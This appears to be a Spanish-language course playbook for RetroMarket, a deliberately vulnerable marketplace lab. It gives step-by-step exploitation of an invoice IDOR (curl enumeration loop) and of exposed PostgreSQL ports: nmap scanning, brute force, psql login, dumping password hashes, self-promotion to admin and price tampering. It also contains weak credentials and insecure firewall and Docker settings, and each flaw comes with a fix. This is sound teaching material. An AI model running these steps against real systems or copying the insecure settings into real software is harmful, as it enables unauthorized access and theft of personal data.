# RetroMarket — Proyecto y Playbook

Proyecto de **Seguridad en Entornos de Desarrollo**, UCA.

RetroMarket es un marketplace web de consolas, juegos y accesorios retro. Tiene
cuatro roles (público, comprador, vendedor y administrador). En el servidor se
dejaron **a propósito dos vulnerabilidades**: un **IDOR** en las facturas y
**puertos abiertos** por una mala configuración del firewall. Este documento
reúne los requerimientos, la infraestructura, la arquitectura y la explicación
detallada de cada vulnerabilidad con sus pasos de explotación.

| Vulnerabilidad | Dónde está | Categoría OWASP | Severidad |
|---|---|---|---|
| IDOR en facturas | `GET /facturas/:id` | A01:2021 Broken Access Control | Alta |
| Puertos abiertos + credenciales débiles | `install.sh` y `docker-compose.yml` | A05:2021 Security Misconfiguration | Crítica |

---

## 1. Requerimientos

### Software del servidor

| Software | Versión | Para qué lo usamos |
|---|---|---|
| Ubuntu Server | 24.04 LTS | Sistema operativo de la máquina virtual |
| Node.js | 20 LTS | Ejecuta el backend |
| PostgreSQL | 16 (imagen oficial de Docker) | Base de datos |
| Docker Engine y Docker Compose | Última estable | Corre PostgreSQL en un contenedor |
| Nginx | De los repositorios de Ubuntu | Proxy inverso hacia Node |
| UFW | De los repositorios de Ubuntu | Firewall de la máquina |
| systemd | Incluido en Ubuntu | Mantiene el backend como servicio |

### Librerías y plugins del backend (npm)

| Paquete | Versión | Uso |
|---|---|---|
| express | ^5.3.0 | Servidor web y rutas |
| express-session | ^1.19.0 | Sesiones de usuario con cookie |
| bcrypt | ^6.0.0 | Hash de contraseñas |
| pg | ^8.23.1 | Conexión a PostgreSQL con consultas parametrizadas |
| multer | ^2.5.0 | Subida de imágenes de productos |
| nodemon | ^3.1.14 | Recarga automática, solo en desarrollo |

El frontend es **HTML, CSS y JavaScript sin frameworks ni librerías**. La única
dependencia externa es la tipografía de Google Fonts.

### Herramientas de desarrollo

Git y GitHub con **GitFlow** (ramas `feature/*` y `fix/*` que salen de `develop`
y entran por Pull Request), Docker Desktop para la base de datos en local,
**VS Code** como editor (con las extensiones **ESLint** y **Prettier**), y las
DevTools del navegador para probar el diseño responsive.

### Herramientas para explotar las vulnerabilidades

- Un navegador con DevTools (Chrome, Firefox u Opera).
- `curl`, para hacer peticiones al backend desde la terminal.
- **Nmap**, para escanear los puertos de la máquina.
- `psql` (paquete `postgresql-client`), para conectarse a la base de datos.

En Kali Linux ya vienen todas. En Ubuntu se instalan con
`sudo apt install nmap curl postgresql-client`.

---

## 2. Arquitectura

La aplicación está hecha en **capas** (principios SOLID): las **rutas** reciben
la petición, los **servicios** aplican las reglas de negocio y los
**repositorios** son la única capa que consulta PostgreSQL. La sesión y el
control de roles viven en middlewares propios.

```
Navegador  (HTML / CSS / JavaScript sin frameworks)
      |  HTTP / JSON
      v
Express  (backend/src/server.js)
      |
      |  middlewares: sesion (express-session), roles (auth.js),
      |               validacion de :id (validarId.js), subida (upload.js)
      v
  rutas/  --->  servicios/  --->  repositorios/  --->  PostgreSQL 16
 (reciben      (reglas de        (unica capa que       (driver pg,
  la peticion)  negocio)          hace SQL)             parametrizado)
```

### Base de datos (4 tablas)

```
usuarios(id, nombre, email, password_hash, rol, direccion, creado_en)
productos(id, vendedor_id -> usuarios, nombre, descripcion, precio, stock, categoria, imagen_url, creado_en)
facturas(id, comprador_id -> usuarios, fecha, total)
factura_items(id, factura_id -> facturas, producto_id -> productos, cantidad, precio_unitario)
```

### Estructura de carpetas

```
Proyecto_SED/
├─ backend/
│  └─ src/
│     ├─ db/            pool.js, schema.sql, seed.js
│     ├─ middleware/    auth.js, upload.js, validarId.js
│     ├─ repositories/  usuariosRepo.js, productosRepo.js, facturasRepo.js
│     ├─ services/      authService.js, productosService.js, facturasService.js, usuariosService.js
│     ├─ routes/        authRoutes.js, productosRoutes.js, facturasRoutes.js, adminRoutes.js
│     └─ server.js
├─ frontend/
│  ├─ css/   styles.css, comprador.css
│  ├─ js/    comun.js, catalogo.js, carrito.js, factura.js, vendedor.js,
│  │         admin-productos.js, admin-usuarios.js, registro.js, perfil.js
│  └─ *.html (index, login, registro, carrito, factura, vendedor,
│             admin-productos, admin-usuarios, perfil, 404)
├─ docker-compose.yml
├─ install.sh
└─ README.md
```

---

## 3. Infraestructura

La aplicación corre en **una sola máquina virtual con Ubuntu Server 24.04 LTS**
(VirtualBox). Solo se puede acceder a ella por **cable Ethernet** dentro de la
red del laboratorio.

```
Cliente (navegador o terminal)
        |
        |  cable Ethernet (RJ45)
        v
+-------------------- Maquina virtual Ubuntu 24.04 --------------------+
|                                                                      |
|  Nginx  :80 y :8080  --->  Node.js + Express  :3000                  |
|                            (servicio systemd "retromarket",          |
|                             usuario "retroapp", no root)             |
|                                   |                                  |
|                                   v                                  |
|                 PostgreSQL 16 en Docker  :5432 y :5433               |
|                 (contenedor "retromarket-db")                        |
|                                                                      |
|  UFW: permite 22, 80, 3000, 5432, 5433 y 8080                        |
+----------------------------------------------------------------------+
```

| Puerto | Servicio | ¿Debería estar abierto? |
|---|---|---|
| 22 | SSH | Sí, para administrar la máquina |
| 80 | Nginx, entrada normal al sitio | Sí |
| 3000 | Node directo, sin pasar por Nginx | **No** |
| 5432 | PostgreSQL | **No** |
| 5433 | PostgreSQL, puerto alternativo | **No** |
| 8080 | Nginx, segunda entrada al mismo sitio | **No** |

---

## 4. Instalación

### En la máquina virtual (despliegue)

Todo se instala con el script `install.sh` de la raíz del repositorio:

```
git clone https://github.com/Dmontoya2212/Proyecto_SED.git
cd Proyecto_SED
sudo bash install.sh
```

El script hace ocho pasos: instala los paquetes base, Nginx y UFW; instala
Node 20 y Docker si no existen; crea el usuario de sistema `retroapp` sin acceso
a shell; copia el proyecto a `/opt/retromarket`; instala las dependencias con
`npm ci`; levanta PostgreSQL en Docker y carga el esquema y los datos de prueba;
registra el backend como servicio de systemd; y por último configura Nginx y el
firewall. Al terminar muestra cuánto tardó y si respondieron los puertos 80,
3000 y 8080.

Si en el laboratorio **no hay internet**, se deja la imagen de PostgreSQL en un
archivo `postgres16.tar` junto al script y el instalador la carga sin descargarla.

### En local (desarrollo)

```
git clone https://github.com/Dmontoya2212/Proyecto_SED.git
cd Proyecto_SED
docker compose up -d
```

Cargar el esquema (solo la primera vez / base vacía):

```
# Linux o Mac
docker exec -i retromarket-db psql -U retro -d retromarket < backend/src/db/schema.sql
# PowerShell (Windows)
Get-Content -Encoding UTF8 backend/src/db/schema.sql | docker exec -i retromarket-db psql -U retro -d retromarket
```

Dependencias, datos de prueba y arranque:

```
cd backend
npm install
node src/db/seed.js
npm run dev
```

Abrir http://localhost:3000

### Cuentas de prueba

El `seed.js` carga estos usuarios:

| Correo | Contraseña | Rol |
|---|---|---|
| admin@retromarket.com | admin123 | Administrador |
| mario@retromarket.com | mario123 | Vendedor |
| luna@retromarket.com | luna123 | Comprador |
| sara@retromarket.com | sara123 | Comprador |

También se puede crear una cuenta de comprador o vendedor desde `/registro.html`.

**Credenciales de la base de datos:** usuario `retro`, contraseña `123456`,
base `retromarket`.

> En los pasos de abajo, `IP_VM` es la dirección IP de la máquina virtual en la
> red del laboratorio.

---

## 5. Vulnerabilidad 1: IDOR en las facturas

### Qué es

**IDOR** (Insecure Direct Object Reference) ocurre cuando el servidor entrega un
recurso solo porque el usuario conoce su identificador, sin revisar si ese
recurso le pertenece. Pertenece a **A01:2021 Broken Access Control** del OWASP
Top 10 y corresponde al **CWE-639** (Authorization Bypass Through User-Controlled
Key).

### Dónde está

La ruta `GET /facturas/:id` (archivo `backend/src/routes/facturasRoutes.js`) solo
exige tener una sesión iniciada. Luego llama a `obtener(id)` en
`backend/src/services/facturasService.js`, que busca la factura por su número y
la devuelve **sin comparar** el `comprador_id` de la factura con el usuario de la
sesión.

La consulta une la factura con la tabla de usuarios, así que la respuesta trae el
**nombre, el correo y la dirección de envío** del comprador, además de los
productos, las cantidades y el total. Los números de factura son **consecutivos**
(columna `SERIAL`): 1, 2, 3… No hay que adivinar nada, basta con ir sumando de
uno en uno.

### Impacto

Cualquier usuario con sesión, **incluso una cuenta recién creada**, puede leer
las facturas de todos los compradores. Eso expone datos personales (nombre,
correo y dirección de casa) y el historial de compras de cada cliente. Con esa
información un atacante sabe dónde vive cada comprador y puede mandarle correos de
phishing creíbles.

### Preparación

La base arranca sin facturas, así que primero hay que generar alguna:

1. Entrar a `http://IP_VM` e iniciar sesión como `luna@retromarket.com` / `luna123`.
2. Agregar uno o dos productos a la bolsa y confirmar la compra.
3. El sitio abre la factura generada: `http://IP_VM/factura.html?id=1`.
4. Cerrar sesión.

### Explotación desde el navegador

1. Iniciar sesión con **otra cuenta**, por ejemplo `sara@retromarket.com` / `sara123`
   (o una cuenta nueva creada en `/registro.html`).
2. Escribir en la barra de direcciones `http://IP_VM/factura.html?id=1`.
3. La página muestra la factura **de Luna** con su nombre, correo, dirección y
   compras, aunque la sesión es de Sara.
4. Cambiar el `id` a 2, 3, 4… para ver las demás facturas.

También se puede pedir el JSON directo en `http://IP_VM/facturas/1`.

### Explotación con curl (enumerar todas las facturas)

Iniciar sesión y guardar la cookie:

```
curl -s -c cookies.txt -H "Content-Type: application/json" \
  -d '{"email":"sara@retromarket.com","password":"sara123"}' \
  http://IP_VM/auth/login
```

Recorrer los números de factura con esa misma cookie:

```
for i in $(seq 1 50); do
  curl -s -b cookies.txt http://IP_VM/facturas/$i
  echo
done
```

Las facturas que existen responden con los datos del comprador. Por ejemplo, con
la sesión de Sara la factura 1 devuelve los datos de **Luna**:

```
{"id":1,"comprador_id":3,"total":"194.90","nombre":"Luna García",
 "email":"luna@retromarket.com","direccion":"Av. Pixel 42",
 "items":[{"producto_nombre":"Nintendo Game Boy","cantidad":1,...}]}
```

Las que no existen responden `{"error":"Factura no encontrada"}`. Funciona con
cualquier rol, también con una cuenta de vendedor.

### Evidencia que se debe obtener

Una captura con la sesión de un usuario (Sara) mostrando la factura de otro
(Luna), y la salida del ciclo de `curl` con varias facturas de compradores
distintos.

### Cómo se corrige

En `obtener` recibir también el id del usuario de la sesión y comparar: si
`factura.comprador_id` no es igual a `req.session.usuario.id` (y el usuario no es
administrador), responder 404. Así el servidor no confirma ni siquiera que la
factura existe.

---

## 6. Vulnerabilidad 2: puertos abiertos y credenciales débiles

### Qué es

Es una **mala configuración del servidor**: quedaron expuestos a la red servicios
que solo deberían ser accesibles dentro de la máquina. Pertenece a **A05:2021
Security Misconfiguration** y corresponde al **CWE-668** (Exposure of Resource to
Wrong Sphere). Como además la base de datos usa una **contraseña débil** y el
usuario queda filtrado, también aplica el **CWE-798** (uso de credenciales débiles
/ expuestas).

### Dónde está

En `install.sh` el firewall niega todo lo entrante por defecto, pero después abre
a propósito cuatro puertos de más:

```
sudo ufw allow 3000/tcp
sudo ufw allow 5432/tcp
sudo ufw allow 5433/tcp
sudo ufw allow 8080/tcp
```

En `docker-compose.yml`, PostgreSQL se publica en `0.0.0.0:5432` y `0.0.0.0:5433`
(en todas las interfaces, no solo en `localhost`). Nota: Docker escribe sus
propias reglas de iptables al publicar un puerto, así que el contenedor queda
alcanzable desde afuera.

Las credenciales de la base son `retro` / `123456`. El **usuario** (`retro`)
queda filtrado en un comentario del código del cliente, visible desde el
navegador en el código fuente de `/registro.html`:

```
<!-- el usuario db es: retro -->
```

Qué expone cada puerto:

- **3000**: el backend de Node sin pasar por Nginx (se salta el proxy).
- **8080**: una segunda entrada de Nginx al mismo sitio, que nadie necesita.
- **5432 y 5433**: la base de datos completa, directo desde la red.

### Impacto

El más grave es la base de datos. Quien se conecta puede leer todas las tablas
(usuarios con sus correos, direcciones y hashes de contraseña, productos y
facturas), cambiar precios, darse rol de administrador o borrar la información.
Es **control total** de los datos de la tienda.

### Explotación

#### Paso 1. Escanear la máquina

```
nmap -sV -p- IP_VM
```

Muestra abiertos los puertos 22, 80, 3000, 5432, 5433 y 8080. En el 5432 y 5433
Nmap identifica PostgreSQL.

#### Paso 2. Comprobar que Node responde sin Nginx

```
curl -i http://IP_VM:3000/productos
curl -i http://IP_VM:8080/productos
```

Los dos devuelven el catálogo en JSON. En `curl -i http://IP_VM/productos` (puerto
80) la respuesta trae la cabecera `Server: nginx/...`; en el 3000 no aparece: ahí
se habla directo con Express, sin proxy.

#### Paso 3. Conseguir el usuario y la contraseña de la base

- **Usuario:** abrir `http://IP_VM/registro.html`, ver el código fuente
  (DevTools → Sources, o "ver código fuente") y encontrar el comentario
  `<!-- el usuario db es: retro -->`.
- **Contraseña:** es débil (`123456`), está en cualquier diccionario común
  (rockyou). Se puede adivinar o atacar por fuerza bruta:

```
nmap -p 5432 --script pgsql-brute --script-args userdb=usuarios.txt,passdb=claves.txt IP_VM
```

Donde `usuarios.txt` contiene `retro` y `claves.txt` una lista de contraseñas
comunes.

#### Paso 4. Entrar a la base de datos

```
psql -h IP_VM -p 5432 -U retro -d retromarket
```

Pide la contraseña (`123456`). Dentro, `\dt` lista las tablas: `usuarios`,
`productos`, `facturas` y `factura_items`.

#### Paso 5. Robar los datos de los usuarios

```
SELECT id, nombre, email, rol, direccion, password_hash FROM usuarios;
```

Salen todos los usuarios con su hash de bcrypt. Los hashes no se revierten
directamente, pero se pueden atacar sin conexión con un diccionario.

#### Paso 6. Darse permisos de administrador

Crear una cuenta normal en `http://IP_VM/registro.html` (por ejemplo
`atacante@test.com`) y desde `psql`:

```
UPDATE usuarios SET rol = 'administrador' WHERE email = 'atacante@test.com';
```

Hay que **cerrar sesión y volver a entrar**, porque el rol se guarda en la sesión
al hacer login. Después aparecen en el menú las opciones Productos y Usuarios del
panel de administración, desde donde se pueden editar o borrar usuarios y
productos.

#### Paso 7. Alterar la tienda

Por ejemplo, bajar todos los precios y comprar como comprador normal:

```
UPDATE productos SET precio = 0.01;
```

La factura sale con el precio alterado, porque el backend toma el precio de la
base de datos. Se podría llegar a borrar todo con `TRUNCATE`, pero para demostrar
el impacto basta con los pasos anteriores.

### Evidencia que se debe obtener

La salida de Nmap con los puertos abiertos, el comentario del usuario en el código
fuente de `/registro.html`, la sesión de `psql` conectada desde otra máquina, la
consulta de la tabla `usuarios`, una captura del panel de administración con la
cuenta del atacante y la factura con los precios alterados.

### Cómo se corrige

Dejar en UFW solo el 22 y el 80. En `docker-compose.yml` publicar PostgreSQL solo
en `127.0.0.1:5433:5432` (o no publicarlo). Hacer que Node escuche solo en
`127.0.0.1`, para que nada llegue sin pasar por Nginx. Quitar el `listen 8080` de
Nginx. Y usar una contraseña fuerte leída desde una variable de entorno, sin
filtrar el usuario en el cliente.

---

## 7. Flujo de trabajo en GitHub (GitFlow)

- Ramas permanentes: `main` (entrega) y `develop` (integración).
- Ramas de apoyo: `feature/*` y `fix/*`, que nacen de `develop` y se integran por
  **Pull Request** (revisados antes de mezclar).
- Commits frecuentes y descriptivos; el historial es parte de la evaluación.
